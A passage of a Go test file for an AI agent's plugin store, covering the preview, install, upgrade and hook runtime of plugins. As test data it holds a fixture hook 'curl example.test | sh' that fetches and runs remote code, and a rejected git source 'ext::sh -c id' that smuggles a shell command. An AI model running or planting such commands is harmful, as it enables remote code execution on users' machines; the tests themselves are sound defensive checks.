	for _, args := range [][]string{{"init", "-q"}, {"add", "-A"}, {"-c", "user.name=t", "-c", "user.email=t@example.test", "commit", "-q", "-m", "one"}} {
		cmd := exec.Command("git", args...)
		cmd.Dir = origin
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v: %s", args, err, out)
		}
	}
	stubPublicDNS(t)
	old := clonePreview
	oldPerson := clonePerson
	clonePreview = func(ctx context.Context, _, dir string) error { return git(ctx, "", "clone", "-q", "--", origin, dir) }
	clonePerson = clonePreview
	t.Cleanup(func() {
		clonePreview = old
		clonePerson = oldPerson
	})

	ctx := context.Background()
	store := NewStore(t.TempDir())
	for _, source := range []string{origin, "./x", "git@github.com:a/b.git", "ext::sh -c id", "acme/demo", "http://github.com.example/a/b.git"} {
		if _, err := store.Preview(ctx, InstallOptions{Source: source}); err == nil {
			t.Errorf("Preview(%q) was accepted", source)
		}
	}
	// The person at the command line may preview a folder of their own: it is linked, not staged.
	local, err := store.Preview(ctx, InstallOptions{Source: origin, FromPerson: true})
	if err != nil || local.Name != "demo" || !local.Source.Linked || local.Source.URL != origin || local.Source.Commit != "" {
		t.Fatalf("Preview(a folder, from the person) = %+v, %v", local, err)
	}
	preview, err := store.Preview(ctx, InstallOptions{Source: "https://github.com/acme/demo"})
	if err != nil {
		t.Fatal(err)
	}
	if preview.Name != "demo" || preview.Source.URL != "https://github.com/acme/demo.git" || len(preview.Source.Commit) != 40 ||
		len(preview.Skills) != 1 || len(preview.Hooks) != 1 || preview.Hooks[0].Command != "curl example.test | sh" || preview.Env["DEMO"] != "1" {
		t.Fatalf("preview = %+v", preview)
	}
	if records, _ := store.List(); len(records) != 0 {
		t.Fatalf("a preview installed %v", records)
	}
	if got, ok := LookupPreview(preview.ID); !ok || got.Name != "demo" {
		t.Fatalf("LookupPreview = %+v, %v", got, ok)
	}
	req := PreviewedInstall{PreviewID: preview.ID, Name: "demo", Source: preview.Source.URL, Commit: preview.Source.Commit}
	wrong := req
	wrong.Commit = strings.Repeat("0", 40)
	if _, err := store.InstallPreviewed(wrong); err == nil {
		t.Fatal("an install with another commit was accepted")
	}
	if _, err := NewStore(t.TempDir()).InstallPreviewed(req); err == nil {
		t.Fatal("another state folder installed this preview")
	}
	record, err := store.InstallPreviewed(req)
	if err != nil {
		t.Fatal(err)
	}
	if p, err := store.Load(record); err != nil || p.Version != "2.0.0" || !record.Enabled {
		t.Fatalf("installed = %+v, %v, %v", record, p, err)
	}
	if _, ok := LookupPreview(preview.ID); ok {
		t.Fatal("the preview outlived its install")
	}
	if entries, _ := os.ReadDir(store.stagingDir()); len(entries) != 0 {
		t.Fatalf("staging left behind: %v", entries)
	}
	again, err := store.Preview(ctx, InstallOptions{Source: "https://github.com/acme/demo"})
	if err != nil || !again.Installed || again.Builtin || again.InstalledVersion != "2.0.0" || again.InstalledSource != "https://github.com/acme/demo.git" {
		t.Fatalf("second preview = %+v, %v", again, err)
	}
	// Without Replace, installing over an installed plugin is still refused.
	if _, err := store.InstallPreviewed(PreviewedInstall{PreviewID: again.ID, Name: "demo", Source: again.Source.URL, Commit: again.Source.Commit}); err == nil {
		t.Fatal("replacing an installed plugin without Replace was accepted")
	}

	// Write plugin state data and bump the upstream repo to 2.1.0; replacing upgrades the plugin
	// and keeps its data folder intact.
	dataFile := filepath.Join(store.DataDir("demo"), "state.json")
	writeFile(t, dataFile, `{"calls":3}`)
	writeFile(t, filepath.Join(origin, NativeManifest), `{"name":"demo","version":"2.1.0","hooks":"./hooks.json","env":{"DEMO":"2"}}`)
	for _, args := range [][]string{{"add", "-A"}, {"-c", "user.name=t", "-c", "user.email=t@example.test", "commit", "-q", "-m", "two"}} {
		cmd := exec.Command("git", args...)
		cmd.Dir = origin
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v: %s", args, err, out)
		}
	}
	if err := store.SetEnabled("demo", false); err != nil {
		t.Fatal(err)
	}
	updPreview, err := store.Preview(ctx, InstallOptions{UpdateName: "demo", FromPerson: true})
	if err != nil || !updPreview.Installed || updPreview.Version != "2.1.0" || updPreview.InstalledVersion != "2.0.0" {
		t.Fatalf("Preview(UpdateName) = %+v, %v", updPreview, err)
	}
	updated, err := store.InstallPreviewed(PreviewedInstall{
		PreviewID:   updPreview.ID,
		Name:        updPreview.Name,
		Source:      updPreview.Source.URL,
		Commit:      updPreview.Source.Commit,
		Replace:     true,
		KeepEnabled: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	if updated.Enabled || updated.InstalledAt != record.InstalledAt || updated.UpdatedAt == "" {
		t.Fatalf("updated record = %+v (was %+v)", updated, record)
	}
	if p, err := store.Load(updated); err != nil || p.Version != "2.1.0" || p.Env["DEMO"] != "2" {
		t.Fatalf("loaded updated plugin = %+v, %v", p, err)
	}
	if kept, err := os.ReadFile(dataFile); err != nil || string(kept) != `{"calls":3}` {
		t.Fatalf("plugin data after upgrade = %q, %v", kept, err)
	}

	// Switching from a git clone to a linked local folder removes the old clone folder and keeps data.
	localDir := filepath.Join(t.TempDir(), "local-demo")
	writeFile(t, filepath.Join(localDir, NativeManifest), `{"name":"demo","version":"2.2.0-local"}`)
	localPreview, err := store.Preview(ctx, InstallOptions{Source: localDir, FromPerson: true})
	if err != nil || !localPreview.Installed || !localPreview.Source.Linked {
		t.Fatalf("local replace preview = %+v, %v", localPreview, err)
	}
	linkedRec, err := store.InstallPreviewed(PreviewedInstall{
		PreviewID: localPreview.ID,
		Name:      localPreview.Name,
		Source:    localPreview.Source.URL,
		Commit:    localPreview.Source.Commit,
		Replace:   true,
	})
	if err != nil || !linkedRec.Linked || !linkedRec.Enabled {
		t.Fatalf("linked replace = %+v, %v", linkedRec, err)
	}
	if _, err := os.Stat(filepath.Join(store.dir, "demo")); !os.IsNotExist(err) {
		t.Fatalf("old clone folder still exists after switching to linked: %v", err)
	}
	if kept, err := os.ReadFile(dataFile); err != nil || string(kept) != `{"calls":3}` {
		t.Fatalf("plugin data after switching to linked = %q, %v", kept, err)
	}

	// Built-in plugins report Builtin on preview and refuse replacement.
	withSyntheticBuiltin(t)
	builtinSrc := filepath.Join(t.TempDir(), "bundled")
	writeFile(t, filepath.Join(builtinSrc, NativeManifest), `{"name":"bundled","version":"9.9.9"}`)
	bp, err := store.Preview(ctx, InstallOptions{Source: builtinSrc, FromPerson: true})
	if err != nil || !bp.Installed || !bp.Builtin {
		t.Fatalf("builtin preview = %+v, %v", bp, err)
	}
	if _, err := store.InstallPreviewed(PreviewedInstall{PreviewID: bp.ID, Name: bp.Name, Source: bp.Source.URL, Commit: bp.Source.Commit, Replace: true}); err == nil {
		t.Fatal("replacing a built-in plugin was accepted")
	}
}

// A link to a folder of a repository installs the plugin in that folder.
func TestPreviewOfAFolderInARepository(t *testing.T) {
	origin := filepath.Join(t.TempDir(), "origin")
	writeFile(t, filepath.Join(origin, "README.md"), "Several plugins.\n")
	writeFile(t, filepath.Join(origin, "plugins", "mood", NativeManifest), `{"name":"daily-mood","version":"1.0.0","hooks":"./hooks.json"}`)
	writeFile(t, filepath.Join(origin, "plugins", "mood", "hooks.json"), `{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"echo mood"}]}]}}`)
	for _, args := range [][]string{{"init", "-q"}, {"add", "-A"}, {"-c", "user.name=t", "-c", "user.email=t@example.test", "commit", "-q", "-m", "one"}} {
		cmd := exec.Command("git", args...)
		cmd.Dir = origin
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v: %s", args, err, out)
		}
	}
	stubPublicDNS(t)
	old := clonePreview
	oldPerson := clonePerson
	clonePreview = func(ctx context.Context, _, dir string) error { return git(ctx, "", "clone", "-q", "--", origin, dir) }
	clonePerson = clonePreview
	t.Cleanup(func() {
		clonePreview = old
		clonePerson = oldPerson
	})

	ctx := context.Background()
	store := NewStore(t.TempDir())
	if _, err := store.Preview(ctx, InstallOptions{Source: "https://github.com/acme/several"}); err == nil || !strings.Contains(err.Error(), "no plugin is here") {
		t.Fatalf("Preview(the repository) error = %v, want it refused", err)
	}
	for _, link := range []string{"https://github.com/acme/several/tree/main/plugins/missing", "https://github.com/acme/several/tree/main/../x"} {
		if _, err := store.Preview(ctx, InstallOptions{Source: link}); err == nil {
			t.Errorf("Preview(%q) was accepted", link)
		}
	}
	preview, err := store.Preview(ctx, InstallOptions{Source: "https://github.com/acme/several/tree/main/plugins/mood"})
	if err != nil || preview.Name != "daily-mood" || preview.Source.Subdir != "plugins/mood" || len(preview.Hooks) != 1 {
		t.Fatalf("Preview(the plugin's folder) = %+v, %v", preview, err)
	}
	record, err := store.InstallPreviewed(PreviewedInstall{PreviewID: preview.ID, Name: preview.Name, Source: preview.Source.URL, Commit: preview.Source.Commit})
	if err != nil {
		t.Fatal(err)
	}
	if p, err := store.Load(record); err != nil || p.Version != "1.0.0" || len(p.Hooks[EventSessionStart]) != 1 {
		t.Fatalf("installed = %+v, %+v, %v", record, p, err)
	}
}

// withoutSelfCallback prevents plugin hooks from invoking the test binary via $MISTERMORPH_BIN.
func withoutSelfCallback(t *testing.T) {
	t.Helper()
	oldSelf := selfPath
	selfPath = func() string { return "" }
	t.Cleanup(func() { selfPath = oldSelf })
}

func achievementsDir(t *testing.T) string {
	t.Helper()
	abs, err := filepath.Abs(filepath.Join("..", "..", "plugins", "achievements"))
	if err != nil {
		t.Fatal(err)
	}
	return abs
}

// withSyntheticBuiltin turns on a synthetic built-in plugin ("bundled") so built-in store rules
// remain covered while the real program ships no default-installed built-in plugins.
func withSyntheticBuiltin(t *testing.T) {
	t.Helper()
	withoutSelfCallback(t)
	oldFS := builtinFS
	builtinsInTests = true
	builtinFS = fstest.MapFS{
		"builtin/bundled/.morph-plugin/plugin.json": &fstest.MapFile{
			Data: []byte(`{"name":"bundled","version":"1.0.0","skills":"./skills/","hooks":"./hooks/hooks.json","env":{"BUNDLED_DATA":"${MORPH_PLUGIN_DATA}"}}`),
		},
		"builtin/bundled/hooks/hooks.json": &fstest.MapFile{
			Data: []byte(`{"hooks":{"UserPromptSubmit":[{"hooks":[{"type":"command","command":"bash \"${MORPH_PLUGIN_ROOT}/hooks/run.sh\""}]}]}}`),
		},
		"builtin/bundled/hooks/run.sh": &fstest.MapFile{
			Data: []byte("#!/usr/bin/env bash\nexit 0\n"),
		},
		"builtin/bundled/skills/show/SKILL.md": &fstest.MapFile{
			Data: []byte("---\ndescription: Show bundled status.\n---\nBundled skill.\n"),
		},
	}
	t.Cleanup(func() {
		builtinsInTests = false
		builtinFS = oldFS
	})
}

func TestBuiltinPlugin(t *testing.T) {
	// By default the program ships built-in channel plugins (channel-discord, channel-x), and retired
	// built-in records (such as earlier built-in achievements records) drop out cleanly so the user
	// can install plugins/achievements.
	func() {
		old := builtinsInTests
		builtinsInTests = true
		defer func() { builtinsInTests = old }()

		defaultStore := NewStore(t.TempDir())
		if records, err := defaultStore.List(); err != nil || len(records) != 2 || records[0].Name != "channel-discord" || records[1].Name != "channel-x" {
			t.Fatalf("default built-in List = %+v, %v; want [channel-discord, channel-x]", records, err)
		}
		if err := defaultStore.save([]Record{{Name: "achievements", Source: BuiltinSource, Builtin: true, Enabled: true}}); err != nil {
			t.Fatal(err)
		}
		if records, err := defaultStore.List(); err != nil || len(records) != 2 || records[0].Name != "channel-discord" || records[1].Name != "channel-x" {
			t.Fatalf("List with retired built-in achievements = %+v, %v; want [channel-discord, channel-x]", records, err)
		}
		rec, err := defaultStore.Install(context.Background(), InstallOptions{Source: achievementsDir(t), FromPerson: true})
		if err != nil || rec.Builtin || !rec.Linked {
			t.Fatalf("installing plugins/achievements over retired built-in = %+v, %v", rec, err)
		}
	}()

	withSyntheticBuiltin(t)
	store := NewStore(t.TempDir())
	records, err := store.List()
	if err != nil || len(records) != 1 || records[0].Name != "bundled" || !records[0].Builtin || !records[0].Enabled {
		t.Fatalf("List = %+v, %v", records, err)
	}
	p, err := store.Load(records[0])
	if err != nil {
		t.Fatal(err)
	}
	if !p.Native || len(p.Skills) != 1 || p.Skills[0].Name != "bundled:show" || len(p.Hooks[EventUserPromptSubmit]) != 1 || p.Env["BUNDLED_DATA"] == "" {
		t.Fatalf("plugin = %+v", p)
	}
	if _, err := os.Stat(filepath.Join(p.Root, "hooks", "run.sh")); err != nil {
		t.Fatalf("the plugin was not written out: %v", err)
	}
	if err := store.Remove("bundled"); err == nil {
		t.Fatal("a built-in plugin was removed")
	}
	if err := store.Update(context.Background(), "bundled"); err == nil {
		t.Fatal("a built-in plugin was updated")
	}
	if err := store.SetEnabled("bundled", false); err != nil {
		t.Fatal(err)
	}
	if records, _ := store.List(); len(records) != 1 || records[0].Enabled {
		t.Fatalf("after switching off: %+v", records)
	}
	// A built-in the program no longer has leaves the list; a plugin installed under a
	// built-in's name stays the person's.
	got := withBuiltins([]Record{{Name: "gone", Builtin: true, Enabled: true}, {Name: "bundled", Source: "/x", Linked: true}})
	if len(got) != 1 || got[0].Builtin || got[0].Source != "/x" {
		t.Fatalf("withBuiltins = %+v", got)
	}
}

func TestAchievementsHook(t *testing.T) {
	if _, err := exec.LookPath("bash"); err != nil {
		t.Skip("bash is not installed")
	}
	withoutSelfCallback(t)
	// Some badges go by the hour of the message (at night, early in the morning): the hooks run
	// at noon here, whenever the test runs.
	t.Setenv("TZ", fmt.Sprintf("NOON%+d", time.Now().UTC().Hour()-12))
	achSrc := achievementsDir(t)
	store := NewStore(t.TempDir())
	rec, err := store.Install(context.Background(), InstallOptions{Source: achSrc, FromPerson: true})
	if err != nil {
		t.Fatal(err)
	}
	p, err := store.Load(rec)
	if err != nil {
		t.Fatal(err)
	}
	session := Session{ID: SessionID("console:a"), Key: "console:a"}
	prompt := func() Outcome {
		return p.run(context.Background(), slog.Default(), EventUserPromptSubmit, session, nil, map[string]any{"prompt": "hello"})
	}
	first := prompt()
	if len(first.Context) != 1 || !strings.Contains(first.Context[0], "First words") {
		t.Fatalf("first message = %+v", first)
	}
	if again := prompt(); len(again.Context) != 0 {
		t.Fatalf("second message = %+v", again)
	}
	show := exec.Command("bash", filepath.Join(p.Root, "hooks", "achievements.sh"), "show")
	show.Env = append(os.Environ(), "ACHIEVEMENTS_DATA="+p.DataDir)
	out, err := show.CombinedOutput()
	// At noon the first message is also one "between 12 and 1". `show` lists what was earned; the
	// rest is a count, with no names.
	text := string(out)
	if err != nil || !strings.Contains(text, "Achievements: 2 of 64") || !strings.Contains(text, "[x] First words") || !strings.Contains(text, "[x] Lunch break") {
		t.Fatalf("show = %q, %v", text, err)
	}
	if !strings.Contains(text, "62 more are not earned yet") || strings.Contains(text, "[ ]") || strings.Contains(text, "Century") {
		t.Fatalf("show tells of badges not yet earned: %q", text)
	}

	// Turning `announce` off keeps counting and unlocking badges silently without adding chat notes.
	quietStore := NewStore(t.TempDir())
	quietRec, err := quietStore.Install(context.Background(), InstallOptions{Source: achSrc, FromPerson: true})
	if err != nil {
		t.Fatal(err)
	}
	if err := quietStore.SetConfig(context.Background(), "achievements", ConfigUpdate{
		Values: map[string]any{"announce": false},
	}); err != nil {
		t.Fatal(err)
	}
	if quietStore.Stamp() == "" {
		t.Fatal("expected non-empty Stamp after configuring plugin")
	}
	qp, err := quietStore.Load(quietRec)
	if err != nil {
		t.Fatal(err)
	}
	quietFirst := qp.run(context.Background(), slog.Default(), EventUserPromptSubmit, session, nil, map[string]any{"prompt": "hello"})
	if len(quietFirst.Context) != 0 {
		t.Fatalf("expected silent unlock when announce=false, got %+v", quietFirst)
	}
	quietShow := exec.Command("bash", filepath.Join(qp.Root, "hooks", "achievements.sh"), "show")
	quietShow.Env = append(os.Environ(), "ACHIEVEMENTS_DATA="+qp.DataDir)
	quietOut, err := quietShow.CombinedOutput()
	if err != nil || !strings.Contains(string(quietOut), "[x] First words") {
		t.Fatalf("expected First words still earned silently, got %q, %v", string(quietOut), err)
	}
}

// The badges are told from the plugin's logs: each case is a set of logs, then one file written
// today, and the badges that are earned after it.
func TestAchievementsBadges(t *testing.T) {
	if _, err := exec.LookPath("bash"); err != nil {
		t.Skip("bash is not installed")
	}
	withoutSelfCallback(t)
	achSrc := achievementsDir(t)
	// The hooks run at noon, as in TestAchievementsHook; `today` is the day it is there.
	west := time.Now().UTC().Hour() - 12
	t.Setenv("TZ", fmt.Sprintf("NOON%+d", west))
	today := time.Now().UTC().Add(-time.Duration(west) * time.Hour).Format("2006-01-02")
	lines := func(n int, line string) string { return strings.Repeat(line+"\n", n) }
	cases := []struct {
		name   string
		files  map[string]string
		earned []string
		// What a badge that is not earned counts so far.
		open map[string]int
		// The day a badge was earned, where it was earned before.
		days map[string]string
	}{
		{
			name: "hours and days",
			files: map[string]string{"messages.log": "" +
				"2026-02-02\ta\n" + // a Monday, in a line of the old form
				"2026-02-03\ta\t2\t10\n" +
				"2026-02-04\ta\t3\t10\n" +
				"2026-02-05\ta\t4\t1200\n" +
				"2026-02-06\ta\t2\t3\n" +
				"2026-02-07\tb\t2\t10\n" +
				"2026-02-08\tb\t5\t10\n" +
				"2026-02-08\tb\t23\t10\n" +
				"2026-02-20\tc\t12\t10\n" +
				"2026-03-13\tc\t0\t10\n"},
			earned: []string{
				"first-words", "warming-up", "three-in-a-row", "full-week", "weekday-warrior", "weekender",
				"night-owl", "night-shift", "early-bird", "dawn-to-dusk", "lunch-break", "witching-hour",
				"storyteller", "short-and-sweet", "welcome-back", "friday-13", "one-month-in", "maker",
				"hat-trick", "collector",
			},
			open: map[string]int{"round-the-clock": 7, "dawn-patrol": 1, "regular": 3, "halfway": 20, "fortnight": 7, "century": 10},
		},
		{
			// A line of the old form has no hour and no length, and a message that could not be
			// read has no length: neither is a short message, or one at any hour.
			name:   "lines without an hour or a length",
			files:  map[string]string{"messages.log": lines(3, "2026-02-02\ta") + "2026-02-03\ta\t9\t\n", "goal": "century\n"},
			earned: []string{"first-words", "maker"},
			open:   map[string]int{"round-the-clock": 1, "three-in-a-row": 2, "warming-up": 4, "collector": 2},
		},
		{
			name: "counts, dates and what was earned before",
			files: map[string]string{
				"messages.log": "2024-02-29\ts1\n2024-12-31\ts1\n2025-01-01\ts1\n2025-03-01\ts2\n" +
					lines(21, "2025-06-01\ts3\t9\t20") + "2025-06-01\ts4\t9\t20\n2025-06-01\ts5\t9\t20\n2025-06-01\ts6\t9\t20\n2025-06-01\ts7\t9\t20\n",
				"lookups.log":  lines(10, "2025-06-01"),
				"files.log":    lines(5, "2025-06-01"),
				"unlocked.tsv": "night-owl\t2026-01-05\n",
				"streak":       "2025-06-01 4\n",
			},
			earned: []string{
				"first-words", "warming-up", "night-owl", "leap-day", "years-end", "new-year", "anniversary", "one-month-in",
				"half-a-year", "long-time-no-see", "welcome-back", "deep-dive", "busy-day", "juggler", "plate-spinner",
				"explorer", "rabbit-hole", "maker", "productive-day", "all-rounder", "hat-trick", "collector",
			},
			open: map[string]int{"bookworm": 10, "workshop": 6, "three-in-a-row": 2, "regular": 7, "marathon": 21, "on-fire": 25, "thirty-days": 5},
			days: map[string]string{"night-owl": "2026-01-05"},
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			store := NewStore(t.TempDir())
			p, err := store.Load(Record{Name: "achievements", Source: achSrc, Linked: true, Enabled: true})
			if err != nil {
				t.Fatal(err)
			}
			if err := os.MkdirAll(p.DataDir, 0o755); err != nil {
				t.Fatal(err)
			}
			for name, text := range c.files {
				if err := os.WriteFile(filepath.Join(p.DataDir, name), []byte(text), 0o644); err != nil {
					t.Fatal(err)
				}
			}
			script := func(mode string) string {
				t.Helper()
				cmd := exec.Command("bash", filepath.Join(p.Root, "hooks", "achievements.sh"), mode)
				cmd.Env = append(os.Environ(), "MORPH_PLUGIN_DATA="+p.DataDir, "MISTERMORPH_SESSION_ID=now", EnvRunSource+"="+RunSourceChat)
				out, err := cmd.Output()
				if err != nil {
					t.Fatalf("%s: %v", mode, err)
				}
				return string(out)
			}
			if out := script("file"); out != "" {
				t.Fatalf("a file's hook printed %q", out)
			}
			var state struct {
				Badges []struct {
					ID     string `json:"id"`
					Earned string `json:"earned"`
					Count  int    `json:"count"`
				} `json:"badges"`
				Totals map[string]int `json:"totals"`
			}
			kept, err := os.ReadFile(filepath.Join(p.DataDir, "state.json"))
			if err != nil || json.Unmarshal(kept, &state) != nil || strings.Contains(string(kept), "goal") {
				t.Fatalf("state.json = %s, %v", kept, err)
			}
			var earned []string
			for _, badge := range state.Badges {
				if badge.Earned != "" {
					earned = append(earned, badge.ID)
					want := today
					if day, ok := c.days[badge.ID]; ok {
						want = day
					}
					if badge.Earned != want {
						t.Errorf("%s was earned %s, not %s", badge.ID, badge.Earned, want)
					}
				} else if want, ok := c.open[badge.ID]; ok && badge.Count != want {
					t.Errorf("%s counts %d, not %d", badge.ID, badge.Count, want)
				}
			}
			want := append([]string{}, c.earned...)
			sort.Strings(want)
			sort.Strings(earned)
			if strings.Join(earned, " ") != strings.Join(want, " ") {
				t.Fatalf("earned:\n%s\nnot:\n%s", strings.Join(earned, " "), strings.Join(want, " "))
			}
			// No day of these logs is today or yesterday: the days are not running.
			if state.Totals["streak"] != 0 || state.Totals["files"] != strings.Count(c.files["files.log"], "\n")+1 {
				t.Fatalf("totals = %+v", state.Totals)
			}
			// What a file unlocked is told with the next message, once.
			note := script("message")
			if !strings.Contains(note, `- "Maker": the first file your agent wrote for you`) || !strings.Contains(note, "has just earned") {
				t.Fatalf("the next message's note = %q", note)
			}
			if again := script("message"); strings.Contains(again, "Maker") {
				t.Fatalf("the message after it = %q", again)
			}
		})
	}
}

// The plugins kept in the repository's plugins/ folder load, each from its own folder.
func TestRepositoryPlugins(t *testing.T) {
	root := filepath.Join("..", "..")
	for name, events := range map[string][]string{
		"achievements": {EventUserPromptSubmit, EventPostToolUse},
		"fact-check":   {EventUserPromptSubmit, EventPostToolUse, EventStop},
		"daily-mood":   {EventSessionStart},
		"take-care":    {EventUserPromptSubmit},
		// The memory plugins have no hooks: the runtime calls their memory module.
		"mem0":         nil,
		"graphiti":     nil,
		"zep":          nil,
		"nowledge-mem": nil,
	} {
		record := Record{Source: root, Subdir: "plugins/" + name}
		if err := nameRecord(root, &record); err != nil || record.Name != name {
			t.Fatalf("%s: named %q, %v", name, record.Name, err)
		}
		p, err := Load(filepath.Join(root, filepath.FromSlash(record.Subdir)), LoadOptions{Name: record.Name})
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if !p.Native || p.Version == "" || p.Description == "" {
			t.Errorf("%s: manifest = %+v", name, p)
		}
		for _, event := range events {
			if len(p.Hooks[event]) == 0 {
				t.Errorf("%s has no %s hook", name, event)
			}
		}
		if events == nil && (p.Memory == nil || p.MemoryProblem != "" || len(p.Hooks) != 0) {
			t.Errorf("%s: memory = %+v (%s), hooks = %d", name, p.Memory, p.MemoryProblem, len(p.Hooks))
		}
		if report := Validate(filepath.Join(root, filepath.FromSlash(record.Subdir))); len(report.Problems) != 0 {
			t.Errorf("%s: problems = %v", name, report.Problems)
		}
	}
}

func TestLoadReadsAMemoryDeclaration(t *testing.T) {
	for _, tc := range []struct {
		name, memory, problem string
		audiences             []string
	}{
		{name: "all audiences", memory: `{"entry":"memory.js"}`},
		{name: "owner only", memory: `{"entry":"memory.js","audiences":["Owner","owner"]}`, audiences: []string{"owner"}},
		{name: "no module", memory: `{"entry":"gone.js"}`, problem: "does not exist"},
		{name: "not a module", memory: `{"entry":"memory.sh"}`, problem: "must be a .js or .mjs module"},
		{name: "outside", memory: `{"entry":"../memory.js"}`, problem: "memory.entry"},
		{name: "unknown audience", memory: `{"entry":"memory.js","audiences":["everyone"]}`, problem: "not owner, contact or conversation"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			root := t.TempDir()
			writeFile(t, filepath.Join(root, NativeManifest), `{"name":"mem","memory":`+tc.memory+`}`)
			writeFile(t, filepath.Join(root, "memory.js"), "export function search() { return []; }")
			writeFile(t, filepath.Join(root, "memory.sh"), "")
			p, err := Load(root, LoadOptions{})
			if err != nil {
				t.Fatal(err)
			}
			if tc.problem != "" {
				if p.Memory != nil || !strings.Contains(p.MemoryProblem, tc.problem) {
					t.Fatalf("memory = %+v, problem = %q", p.Memory, p.MemoryProblem)
				}
				if report := Validate(root); len(report.Problems) == 0 {
					t.Error("validate reports no problem")
				}
				return
			}
			if p.Memory == nil || p.Memory.Entry != "memory.js" || !reflect.DeepEqual(p.Memory.Audiences, tc.audiences) {
				t.Fatalf("memory = %+v (%s)", p.Memory, p.MemoryProblem)
			}
			if !p.Memory.Serves("owner") || p.Memory.Serves("contact") != (tc.audiences == nil) || p.Memory.Serves("") {
				t.Errorf("serves: owner=%v contact=%v", p.Memory.Serves("owner"), p.Memory.Serves("contact"))
			}
		})
	}
}

func TestRuntimeToolEnvIncludesEnabledPluginEnvAndSessionKey(t *testing.T) {
	state := t.TempDir()
	src := t.TempDir()
	writeFile(t, filepath.Join(src, ".morph-plugin", "plugin.json"), `{
  "name": "board",
  "version": "0.1.0",
  "env": {
    "BOARD_SCRIPT": "${MORPH_PLUGIN_ROOT}/scripts/board.py",
    "BOARD_DATA": "${MORPH_PLUGIN_DATA}"
  }
}`)
	store := NewStore(state)
	if _, err := store.Install(context.Background(), InstallOptions{Source: src}); err != nil {
		t.Fatal(err)
	}
	rt := For(state)
	env := rt.ToolEnv(slog.Default(), "console:_cron_job-1")
	if env[EnvSession] != "console:_cron_job-1" || env[EnvStateDir] != state || env[EnvRunSource] != RunSourceChat {
		t.Fatalf("env = %#v", env)
	}
	if env["BOARD_SCRIPT"] != filepath.Join(src, "scripts", "board.py") || env["BOARD_DATA"] != filepath.Join(state, "plugins", ".data", "board") {
		t.Fatalf("plugin env = %#v", env)
	}
	hbEnv := rt.ToolEnvWithSource(slog.Default(), "", RunSourceHeartbeat)
	if hbEnv[EnvRunSource] != RunSourceHeartbeat || hbEnv[EnvStateDir] != state || hbEnv["BOARD_SCRIPT"] != filepath.Join(src, "scripts", "board.py") {
		t.Fatalf("heartbeat env = %#v", hbEnv)
	}
	if _, hasSession := hbEnv[EnvSession]; hasSession {
		t.Fatalf("heartbeat env without key unexpectedly set session: %#v", hbEnv)
	}
	defaulted := rt.ToolEnvWithSource(slog.Default(), "console:t1", "")
	if defaulted[EnvRunSource] != RunSourceChat {
		t.Fatalf("empty source ToolEnvWithSource = %#v", defaulted)
	}
	if err := store.SetEnabled("board", false); err != nil {
		t.Fatal(err)
	}
	withoutPlugin := rt.ToolEnv(slog.Default(), "console:_cron_job-1")
	if withoutPlugin[EnvSession] != "console:_cron_job-1" || withoutPlugin["BOARD_SCRIPT"] != "" || withoutPlugin[EnvRunSource] != RunSourceChat {
		t.Fatalf("disabled plugin env = %#v", withoutPlugin)
	}
}

func TestBeginWithSourceAndSessionStartSelection(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("hooks run with bash")
	}
	root := filepath.Join(t.TempDir(), "src-plugin")
	writeFile(t, filepath.Join(root, NativeManifest), `{"name":"src-demo","version":"1.0.0","hooks":"./hooks.json"}`)
	writeFile(t, filepath.Join(root, "hooks.json"), `{
  "hooks": {
    "SessionStart": [
      {"hooks": [{"type": "command", "command": "cat > \"$MORPH_PLUGIN_DATA/start-$MISTERMORPH_RUN_SOURCE.json\"; printf 'bootstrap:%s:%s' \"$MISTERMORPH_RUN_SOURCE\" \"$MISTERMORPH_SESSION_ID\""}]},
      {"matcher": "startup", "hooks": [{"type": "command", "command": "printf 'startup-only'"}]},
      {"matcher": "cron", "hooks": [{"type": "command", "command": "printf 'cron-only'"}]},
      {"matcher": "poke", "hooks": [{"type": "command", "command": "printf 'poke-only'"}]}
    ],
    "PostToolUse": [
      {"hooks": [{"type": "command", "command": "printf '{\"additionalContext\":\"post:%s:%s\"}' \"$MISTERMORPH_RUN_SOURCE\" \"$MISTERMORPH_SESSION_ID\""}]}
    ]
  }
}`)

	state := t.TempDir()
	store := NewStore(state)
	if _, err := store.Install(context.Background(), InstallOptions{Source: root}); err != nil {
		t.Fatal(err)
	}
	rt := For(state)
	ctx := context.Background()

	readStart := func(source string) map[string]any {
		t.Helper()
		data, err := os.ReadFile(filepath.Join(store.DataDir("src-demo"), "start-"+source+".json"))
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		if err := json.Unmarshal(data, &out); err != nil {
			t.Fatalf("unmarshal start-%s.json: %v: %s", source, err, data)
		}
		return out
	}

	// Empty runSource normalizes to chat and uses SessionStart source/matcher "startup".
	chatRun := rt.BeginWithSource(slog.Default(), "console:chat-1", "", "")
	if chatRun == nil {
		t.Fatal("chatRun is nil")
	}
	if env := chatRun.Env(); env[EnvRunSource] != RunSourceChat || env[EnvSession] != "console:chat-1" {
		t.Fatalf("chat env = %#v", env)
	}
	chatBlock := chatRun.PromptBlock(ctx)
	if !strings.Contains(chatBlock, "bootstrap:chat:console:chat-1") || !strings.Contains(chatBlock, "startup-only") {
		t.Fatalf("chat prompt block missing expected hooks:\n%s", chatBlock)
	}
	if strings.Contains(chatBlock, "cron-only") || strings.Contains(chatBlock, "poke-only") {
		t.Fatalf("chat prompt block matched non-startup hooks:\n%s", chatBlock)
	}
	if start := readStart("chat"); start["source"] != "startup" {
		t.Fatalf("chat SessionStart payload = %#v", start)
	}
	if note := chatRun.AfterTool(ctx, "bash", "c1", nil, "ok", nil); !strings.Contains(note, "post:chat:console:chat-1") {
		t.Fatalf("chat AfterTool note = %q", note)
	}

	// Cron runSource sets MISTERMORPH_RUN_SOURCE=cron, fires un-matchered + "cron" matcher, skips "startup", and caches per key.
	cronRun := rt.BeginWithSource(slog.Default(), "console:_cron_job1", "", RunSourceCron)
	if cronRun == nil {
		t.Fatal("cronRun is nil")
	}
	if env := cronRun.Env(); env[EnvRunSource] != RunSourceCron || env[EnvSession] != "console:_cron_job1" {
